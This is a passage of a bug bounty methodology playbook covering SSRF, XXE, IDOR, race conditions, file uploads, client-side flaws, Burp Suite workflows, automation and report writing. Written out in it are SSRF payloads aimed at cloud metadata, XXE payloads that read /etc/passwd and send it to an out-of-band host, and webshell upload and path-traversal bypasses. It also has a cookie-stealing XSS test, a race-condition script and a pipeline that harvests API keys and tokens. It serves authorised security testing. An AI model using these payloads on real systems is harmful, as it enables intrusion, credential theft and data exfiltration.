→ webhook_url, redirect_url, image_url, fetch_url, callback

Test payloads:
→ http://collaborator.net (OOB detection)
→ http://169.254.169.254/latest/meta-data/ (AWS IMDSv1)
→ http://metadata.google.internal/computeMetadata/v1/ (GCP)
→ http://localhost/admin, http://127.0.0.1:8080/internal

Bypass:
→ http://0x7f000001 (hex IP)
→ http://2130706433 (decimal IP)
→ http://127.1 (short IP)
→ http://spoofed-domain-pointing-to-127.0.0.1.attacker.com
```

### XXE
```
Basic XXE:
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>

OOB XXE:
<!DOCTYPE root [
  <!ENTITY % dtd SYSTEM "http://collaborator.net/evil.dtd">
  %dtd;
]>

Blind via error:
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://collab.net/?x=%file;'>">
%eval;%exfil;
```

## ✅ Injection Checklist
- [ ] All input parameters tested for SQLi (error, boolean, time-based, OOB)
- [ ] NoSQL injection tested on MongoDB/document DB applications
- [ ] SSTI tested on all text-rendering parameters
- [ ] SSRF tested on all URL/IP-accepting parameters
- [ ] XXE tested on all XML-accepting endpoints (including file uploads)
- [ ] Command injection tested on system-integration endpoints
- [ ] LDAP injection tested on directory-integrated auth
- [ ] Burp Collaborator used for OOB detection on all blind injection classes

---

# 7. Access Control & IDOR

## 🎯 Objective
Identify every place where a user can access or modify resources that belong to another user, or access functionality beyond their privilege level.

## 🧠 Mindset Strategy
Every object ID is a potential IDOR. Every admin function is a potential BFLA. The question is never "is this a secret ID?" but "does the server validate ownership?"

## 🛠 Burp Suite Pro Workflow
- **Proxy > Match & Replace:** Swap Account A token for Account B token
- **Intruder:** Enumerate object IDs systematically
- **Comparer:** Diff responses between roles to identify hidden data
- **Extensions:** AuthMatrix, Autorize (auto-test all requests with secondary session)

### Autorize Workflow
```
1. Install Autorize from BApp Store
2. Configure low-privilege session cookie in Autorize
3. Browse application with high-privilege session
4. Autorize replays each request with low-priv session
5. Review results: Bypassed (red) = IDOR/BFLA confirmed
```

## 🔎 Testing Process

### IDOR Testing Matrix
```
Object types to test:
→ User accounts: /api/users/{id}
→ Orders: /api/orders/{id}
→ Files/documents: /api/files/{id}
→ Messages: /api/messages/{thread_id}
→ Invoices: /api/invoices/{id}
→ Admin operations: /api/admin/users/{id}/delete

ID types to enumerate:
→ Sequential integers: 1, 2, 3
→ UUIDs: from own account → try observed UUIDs
→ Hashed IDs: check if predictable (MD5(user_id+salt))
→ Encoded IDs: base64 decode → modify → re-encode
```

### Horizontal vs Vertical Privilege Escalation
| Type | Description | Example |
|---|---|---|
| Horizontal IDOR | Access another user's same-role resource | User A reads User B's messages |
| Vertical IDOR | Access higher-privilege resource | User accesses admin endpoint |
| Function-level | Use admin functionality as user | User calls admin delete |
| Data-level | See more data than authorized | User sees other users' PII in response |

### Advanced IDOR Patterns
```
Test: Indirect reference
→ GET /api/account/settings → response includes internal_user_id: 1234
→ Use internal_user_id in other endpoints

Test: Reference in request body
→ POST /api/messages {"to_user_id": 456} → change to victim's ID

Test: Chained IDOR (multi-step)
→ Step 1: GET /api/users/1 → get email
→ Step 2: POST /api/password-reset {"email": "victim@email.com"}
→ Combine for account takeover

Test: IDOR in file references
→ GET /api/files?name=report.pdf
→ Change to: ../../../etc/passwd (path traversal)
→ Change to: other-user-report.pdf (guessing)
```

## ✅ IDOR/ACL Checklist
- [ ] Autorize configured and all authenticated requests replayed with low-priv session
- [ ] All object ID types enumerated (numeric, UUID, encoded)
- [ ] Horizontal privilege: own resources vs other users' resources
- [ ] Vertical privilege: user-level access to admin functions
- [ ] Function-level: admin actions tested with user credentials
- [ ] Indirect references identified and tested
- [ ] Chained IDOR scenarios evaluated
- [ ] File references tested for path traversal

---

# 8. Race Conditions & Concurrency

## 🎯 Objective
Exploit the window of time between a security check and the action it protects. TOCTOU (Time of Check to Time of Use) vulnerabilities are prevalent in modern web applications.

## 🧠 Mindset Strategy
The race condition exists in the gap between: **CHECK → GAP → USE**. Your goal is to make multiple requests hit the gap simultaneously. The narrower the gap, the more concurrent requests you need.

## 🛠 Burp Suite Pro Workflow
- **Repeater (HTTP/2 Single Packet):** Send 20-30 requests in a single TCP frame to eliminate network jitter
- **Turbo Intruder:** High-concurrency race condition testing with custom scripts
- **Logger:** Observe timing patterns in responses

## 🔎 Testing Process

### Single Endpoint Race (Classic)
```
Target: Balance check → debit
Target: Coupon check → mark used
Target: Rate limit check → increment counter

Method: Burp Repeater HTTP/2 Single Packet Attack
1. Send request to Repeater
2. Duplicate tab 20-50 times
3. Select all tabs → "Send Group (Parallel)"
4. Observe: multiple 200 OK responses to single-use action?
```

### Multi-Endpoint Race (Connection Warming)
```
Scenario: 
Step 1: POST /api/transfer/initiate (returns transaction_id)
Step 2: POST /api/transfer/confirm/{transaction_id}

Race: Initiate transfer × 1, Confirm × N parallel

Connection Warming Technique:
→ Send 1-2 "warm-up" requests to establish connection
→ Then send race requests in parallel on warmed connections
→ Eliminates connection setup latency from race window
```

### Turbo Intruder Race Template
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=30,
                          requestsPerConnection=100,
                          pipeline=False)
    # Send 50 concurrent requests
    for i in range(50):
        engine.queue(target.req, str(i))

def handleResponse(req, interesting):
    # Flag non-429 responses as interesting
    if req.status != 429:
        table.add(req)
```

### High-Value Race Condition Targets
| Target | Race Type | Impact |
|---|---|---|
| Fund transfers | Balance TOCTOU | Double spend |
| Coupon redemption | Single-use bypass | Unlimited discount |
| Referral bonuses | Credit assignment | Unlimited credit |
| Rate limiting | Counter bypass | Account abuse |
| Inventory purchase | Oversell | Negative stock |
| Account deletion + action | Use-after-delete | Orphaned data access |
| Email OTP validation | Token reuse | Auth bypass |
| Free trial activation | Multiple activations | Unlimited trials |

## ✅ Race Condition Checklist
- [ ] All single-use token/coupon endpoints tested
- [ ] Balance transfer endpoints tested (HTTP/2 single-packet)
- [ ] Rate limit counter endpoints tested
- [ ] Inventory purchase flow tested
- [ ] Multi-step confirmation flows tested for parallel exploitation
- [ ] Turbo Intruder used for high-concurrency scenarios
- [ ] Connection warming technique applied for multi-endpoint races
- [ ] Response timing analyzed for partial success indicators

---

# 9. File Handling

## 🎯 Objective
Identify every file upload, download, and processing vulnerability that can lead to RCE, path traversal, stored XSS, or SSRF.

## 🛠 Burp Suite Pro Workflow
- **Repeater:** Manually modify file upload requests (filename, content-type, content)
- **Intruder:** Fuzz file extensions and MIME types
- **Collaborator:** Detect SSRF via SVG/XML file processing

## 🔎 Testing Process

### File Upload Testing
```
Test 1: Extension bypass
→ Upload: shell.php → blocked
→ Test: shell.php5, shell.php3, shell.phtml, shell.shtml
→ Test: shell.PHP (case variation)
→ Test: shell.php.jpg (double extension)
→ Test: shell.php%00.jpg (null byte, legacy)

Test 2: Content-type bypass
→ Upload PHP file with Content-Type: image/jpeg
→ Upload PHP file with valid JPEG magic bytes + PHP code

Test 3: Path traversal in filename
→ Filename: ../../../../var/www/html/shell.php
→ Filename: ../uploads/shell.php
→ Filename: ....//....//shell.php (filter bypass)

Test 4: Archive extraction (Zip Slip)
→ Create ZIP containing ../../../evil.php
→ Upload archive → does server extract and place file outside intended directory?

Test 5: SVG as XSS vector
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.cookie)</script>
</svg>

Test 6: XML-based file formats (DOCX, XLSX)
→ Insert XXE payload in document.xml within archive
```

### File Download / Path Traversal
```
Test: Path traversal in download endpoints
→ GET /api/files/download?file=report.pdf
→ Test: ?file=../../../etc/passwd
→ Test: ?file=....//....//etc//passwd (filter bypass)
→ Test: ?file=%2e%2e%2f%2e%2e%2fetc/passwd (URL encoding)

Test: Local file inclusion
→ GET /api/template?name=invoice
→ Test: ?name=../../../../etc/passwd
```

## ✅ File Handling Checklist
- [ ] File extension bypass tested (all PHP variants, polyglots)
- [ ] Content-type bypass tested
- [ ] Filename path traversal tested
- [ ] Zip Slip tested on archive uploads
- [ ] SVG upload tested for XSS
- [ ] XML-based file formats tested for XXE
- [ ] File download path traversal tested
- [ ] File processing SSRF tested (image URL import, PDF generation)
- [ ] Stored files accessible without authentication?

---

# 10. Client-Side & Frontend Security

## 🎯 Objective
Identify client-side vulnerabilities that enable session hijacking, data exfiltration, phishing, or pivot to server-side attacks.

## 🛠 Burp Suite Pro Workflow
- **Passive Scanner:** Detect reflected XSS, open redirects automatically
- **DOM Invader (Burp Browser):** Automated DOM XSS source/sink tracing
- **Repeater:** Test CSP bypass, clickjacking, CORS
- **Collaborator:** DNS exfiltration via XSS payloads

## 🔎 Testing Process

### XSS
```
Reflected XSS entry points:
→ Search parameters, error messages, 404 pages, redirect parameters

Stored XSS entry points:
→ Profile fields, comments, product names, notification content

DOM XSS methodology:
→ Open Burp Browser → enable DOM Invader
→ Trace: URL hash → innerHTML, document.write, eval, location.href
→ Sources: location.search, location.hash, document.referrer, postMessage
→ Sinks: innerHTML, document.write, eval, setTimeout(string), location.href
```

### CORS Misconfiguration
```
Test: Arbitrary origin reflection
→ Add header: Origin: https://evil.com
→ Observe response: Access-Control-Allow-Origin: https://evil.com → CORS vuln
→ Also check: Access-Control-Allow-Credentials: true

Test: Null origin
→ Origin: null
→ Exploitable via sandboxed iframe

Test: Subdomain wildcard
→ Origin: https://evil.target.com (if wildcard on subdomains)
```

### CSP Bypass
```
Check: Content-Security-Policy response header
Analyze: Are there bypass opportunities?
→ 'unsafe-inline' or 'unsafe-eval' present → XSS possible
→ Trusted CDN in script-src → look for JSONP endpoints on that CDN
→ data: URI allowed → base64 XSS
→ script-src 'nonce-...' → look for nonce leakage
```

### Clickjacking
```
Test: X-Frame-Options header missing → frame in iframe
Test: CSP frame-ancestors missing or permissive
Exploit: Combine with CSRF for clickjacking → CSRF chain
```

## ✅ Client-Side Checklist
- [ ] All user-input reflection points tested for XSS
- [ ] DOM Invader run on all dynamic pages
- [ ] CORS tested on all API endpoints
- [ ] CSP analyzed for bypasses
- [ ] Clickjacking tested on sensitive action pages
- [ ] PostMessage handlers reviewed for origin validation
- [ ] LocalStorage/sessionStorage sensitive data stored?
- [ ] Open redirect parameters tested (including for OAuth abuse)
- [ ] JSONP endpoints tested for data exposure

---

# 11. Advanced Burp Suite Pro Workflows

## 🎯 Objective
Use Burp Suite Pro as an integrated offensive platform, not just a proxy. Master workflows that multiply testing efficiency.

## Extension Arsenal

| Extension | Purpose | Key Use Case |
|---|---|---|
| **Param Miner** | Discover hidden parameters | Hidden params in all request types |
| **Autorize** | Auto-test access control | IDOR/BFLA at scale |
| **Turbo Intruder** | High-speed concurrent requests | Race conditions |
| **JSON Web Tokens** | JWT manipulation | JWT attacks |
| **OpenAPI Parser** | Import API specs | Full endpoint coverage |
| **Active Scan++** | Enhanced active scanning | More injection detections |
| **Hackvertor** | Encoding/transformation | WAF bypass payloads |
| **Logger++** | Advanced request logging | Traffic filtering |
| **HTTP Request Smuggler** | Request smuggling detection | CL.TE/TE.CL attacks |
| **DOM Invader** | DOM XSS | Client-side sinks |
| **Freddy** | Deserialization detection | Java/PHP/Python gadget chains |
| **Upload Scanner** | File upload fuzzing | Extension/MIME bypass |

## Macro & Session Handling Workflow

### Multi-Step Auth Macro
```
Burp Settings → Sessions → Macros → Add

1. Click "Record macro"
2. Navigate: Login → 2FA → Dashboard
3. Define parameters to extract: csrfToken, sessionId
4. Set "Update parameter" rules for each token
5. Apply to Session Handling Rule with scope restriction

Use case: Maintain session during active scanning of post-auth surface
```

### Token Rotation Rule
```
Settings → Sessions → Session Handling Rules → Add
→ Rule: "Use a macro to fetch a new token"
→ Scope: Target host = target.com, URL match = /api/*
→ Macro: Recorded login flow
→ Extraction: CSRF token from response
→ Update request with extracted token
```

## Collaborator Usage Strategy
```
Use Collaborator for:
→ Blind SQLi OOB: DNS lookup confirms injection
→ Blind SSRF: HTTP request to Collaborator domain
→ Blind XXE: DTD-based exfiltration
→ Blind RCE: Ping/DNS from exec context
→ Blind XSS: Script tag loading Collaborator URL

Setup:
→ Burp → Collaborator tab → Copy to clipboard
→ Insert into payload: http://YOUR_COLLAB_ID.oastify.com
→ Monitor Collaborator tab for incoming requests
```

## Comparer Workflow
```
Use case 1: Role comparison
→ Request A: GET /api/admin/users (admin session)
→ Request B: GET /api/admin/users (user session)
→ Compare responses: missing data = hidden info = BFLA/IDOR

Use case 2: State comparison
→ Request A: GET /api/orders/123 (before payment)
→ Request B: GET /api/orders/123 (after payment manipulation)
→ Compare: did state change as expected?

Use case 3: WAF bypass
→ Compare response to blocked payload vs bypass variant
→ Identify exact character/encoding that triggers WAF
```

---

# 12. Automation & Scaling

## 🎯 Objective
Build automation that handles recon and low-hanging fruit at scale, freeing your manual time for high-value logic testing.

## Automation Stack
```bash
# Full recon pipeline
cat targets.txt | while read domain; do
    subfinder -d $domain -all -silent
    amass enum -passive -d $domain
done | sort -u | dnsx -silent | httpx -silent -o live.txt

# Vulnerability scanning
nuclei -l live.txt -t ~/nuclei-templates/ -severity medium,high,critical -o nuclei_results.txt

# JS secret hunting
cat live.txt | gau | grep "\.js$" | httpx -silent | xargs -I{} curl -s {} | \
    grep -Eo "(api_key|apikey|secret|token|password|passwd)[^\"']*[\"'][^\"']{10,}" > secrets.txt
```

## Scaling Strategy for Large Programs

### Phase 1: Automated Triage (Hours 0-4)
- Full asset discovery pipeline
- Nuclei scan for known CVEs and misconfigs
- JS file secret scanning
- Subdomain takeover checking

### Phase 2: Targeted Manual Testing (Hours 4-20)
- Focus on highest-value assets (main app, payment systems, admin panels)
- Business logic testing on core features
- API surface manual review

### Phase 3: Depth Testing (Hours 20+)
- Race conditions on identified targets
- Logic flaw chains for severity escalation
- Unique feature testing

## Prioritization Framework

```
Priority Matrix:

High Impact × High Probability = TEST IMMEDIATELY
→ Authentication endpoints
→ Payment and order flows
→ Admin functionality with auth bypass vectors

High Impact × Low Probability = TEST WITH AUTOMATION
→ Mass injection fuzzing
→ Blind vulnerability detection

Low Impact × High Probability = BATCH AND REPORT
→ Missing security headers
→ Information disclosure

Low Impact × Low Probability = SKIP OR DEFER
→ Self-XSS
→ Rate limiting on non-sensitive endpoints
```

---

# 13. Report Writing Strategy

## 🎯 Objective
Write reports that communicate maximum impact, get triaged as intended severity, and result in valid payouts.

## Report Structure
```
Title: [Vulnerability Type] in [Feature] allows [Impact] via [Technique]
Good: "IDOR in Order API allows any authenticated user to view, modify, and delete other users' orders"
Bad: "IDOR vulnerability found"

Sections:
1. Summary (2-3 sentences: what, where, impact)
2. Severity Justification (CVSS + business impact reasoning)
3. Environment (URL, method, parameters)
4. Steps to Reproduce (numbered, exact, reproducible)
5. Proof of Concept (curl command or Burp request)
6. Impact (specific data/functionality affected, business consequence)
7. Remediation (actionable, specific recommendation)
```

## Severity Maximization Strategy

### Turning Medium into Critical
```
XSS → Account Takeover chain:
XSS + session cookie without HttpOnly = steal session token = ATO = Critical

IDOR → Mass Data Exfiltration:
Single IDOR + sequential ID enumeration = all user PII = Critical

SSRF → Cloud Credential Exfiltration:
SSRF + AWS IMDS v1 = IAM credentials = Cloud compromise = Critical

Auth Bypass → Payment Bypass:
Auth bypass on payment API = process orders without payment = Financial loss = Critical
```

## Bug Chaining Methodology
```
Chain construction framework:
1. Identify 2-3 medium/low severity bugs
2. Ask: can Bug A's output be used as input for Bug B?
3. Map the chain: Bug A (access X) → Bug B (use X for Y) → Bug C (Y enables Z)
4. Calculate combined impact: is it greater than sum of parts?
5. Report as a single chained vulnerability at highest severity

Example chain:
→ Open redirect (Low) + OAuth flow (requires trusted redirect) = OAuth takeover (Critical)
→ IDOR on user ID (Medium) + Password reset uses user ID (Medium) = ATO (Critical)
→ HTML injection (Low) + PDF generation (renders HTML) = SSRF via PDF (High/Critical)
```

## Bug Triage Decision Tree
```
Is there confidentiality impact?
→ Yes: Can it expose PII/credentials/sensitive data?
   → Yes → High/Critical (depending on scale)
   → No → Medium

Is there integrity impact?
→ Yes: Can it modify data, bypass payments, or escalate privileges?
   → Yes, financial → Critical
   → Yes, data → High
   → Yes, minor data → Medium

Is there availability impact?
→ Yes: DoS on primary functionality?
   → Yes → High
   → No → Low/Medium

Authentication bypass?
→ Yes → Critical minimum

Requires interaction from other user?
→ Reduces one severity level unless impact is ATO or RCE
```

---

# 14. High-Impact Bug Checklist

## 🏆 High Probability Findings

> These represent the highest-ROI targets in modern web bug bounty based on real-world triage patterns.

- [ ] **IDOR on core resource** — user data, orders, messages accessible by ID manipulation
- [ ] **Price manipulation** — client-supplied price accepted server-side
- [ ] **Race condition on coupon/transfer** — single-use resource used multiple times
- [ ] **JWT alg:none or key confusion** — forged authentication token
- [ ] **SSRF via URL parameter** — internal service access or cloud metadata
- [ ] **Mass assignment on user object** — role or privileged field elevation
- [ ] **OAuth redirect_uri bypass** — code/token theft via crafted redirect
- [ ] **Password reset host injection** — reset link sent to attacker-controlled domain
- [ ] **File upload to RCE** — PHP/JSP webshell uploaded
- [ ] **GraphQL BOLA** — another user's data accessible via GraphQL query
- [ ] **API versioning downgrade** — older version lacks security controls of current
- [ ] **CORS with credentials** — sensitive data readable cross-origin
- [ ] **Stored XSS to ATO** — admin context XSS for account takeover
- [ ] **Workflow bypass (skip payment)** — order fulfillment without payment
- [ ] **Account takeover via IDOR on email change** — change victim email to attacker's
- [ ] **Subdomain takeover** — dangling DNS pointing to unclaimed cloud resource
- [ ] **XXE via file upload** — DOCX/XLSX/SVG with entity injection
- [ ] **Parameter pollution for privilege escalation** — role param injected
- [ ] **Broken sequence allowing free upgrade** — subscription state machine bypass
- [ ] **Replay of single-use action token** — email OTP/password reset token reuse

---

# 15. Personal Workflow Optimization

## 🎯 Objective
Build a repeatable, high-efficiency workflow that maximizes your hourly finding rate.

## Daily Testing Workflow Template

```
Session Start (30 min):
□ Review program scope for updates
□ Run recon pipeline on any new assets
□ Check nuclei output from overnight automation

Core Testing Block (2-3 hrs):
□ Select 1-2 target features for deep testing
□ Map business logic for selected features
□ Execute business logic test cases from Section 4
□ Test API endpoints related to selected features

Breadth Pass (1 hr):
□ Review Autorize findings from session browsing
□ Check Param Miner results
□ Review any interesting items in Burp Logger

Session Close (30 min):
□ Document all potential findings in notes
□ Rate potential findings by probability × impact
□ Queue highest-priority items for next session
□ Draft report outlines for confirmed bugs
```

## Mental Models for Elite Bug Hunting

**The Assumption Violation Model:**
> Find the assumption → violate it → observe consequence

**The State Machine Model:**
> Map valid states → test invalid/unexpected state transitions

**The Trust Boundary Model:**
> Identify where user-controlled data crosses a trust boundary → test there

**The Attacker Story Model:**
> Write a story: "As an attacker, I can [action] by [technique] to achieve [goal]" — if the story makes sense, test it

**The Feature Abuse Model:**
> Every feature has an intended use. Ask: what is the worst thing you could do if this feature worked "correctly" but was given adversarial input?

## Scaling for Large Programs

```
Asset Tier System:
→ Tier 1 (Critical): Main application, payment systems, auth endpoints
   - Full manual testing, all sections of this methodology
→ Tier 2 (High): Admin panels, API gateways, internal tools
   - Manual auth testing + logic testing + IDOR
→ Tier 3 (Medium): Subdomains with limited functionality
   - Automated scanning + manual review of findings
→ Tier 4 (Low): Static sites, CDN assets, documentation
   - Automated only, quick manual review
```

---

## 🧭 Prioritization Framework Summary

| Criteria | Weight | Score (1-5) |
|---|---|---|
| Financial impact potential | 40% | — |
| Data exposure (PII/credentials) | 30% | — |
| Authentication/auth bypass | 20% | — |
| Difficulty to exploit | -10% | — |
| **Weighted Total** | **100%** | **— / 5.0** |

> Score each potential finding. Prioritize testing and reporting in order of weighted score.

---

## 📌 Final Notes

> **This methodology is a living document.** Every program has unique surfaces, unique tech stacks, and unique logic. Use this as a foundation — not a ceiling.
>
> The best hunters in the world are not following checklists more carefully than everyone else. They are **thinking more creatively** about what each feature does, what assumptions it makes, and what happens when those assumptions are systematically violated.
>
> **Master the mindset. The techniques will follow.**

---

*Internal Red Team Playbook | Elite Bug Bounty Methodology*
*Optimize. Iterate. Escalate.*
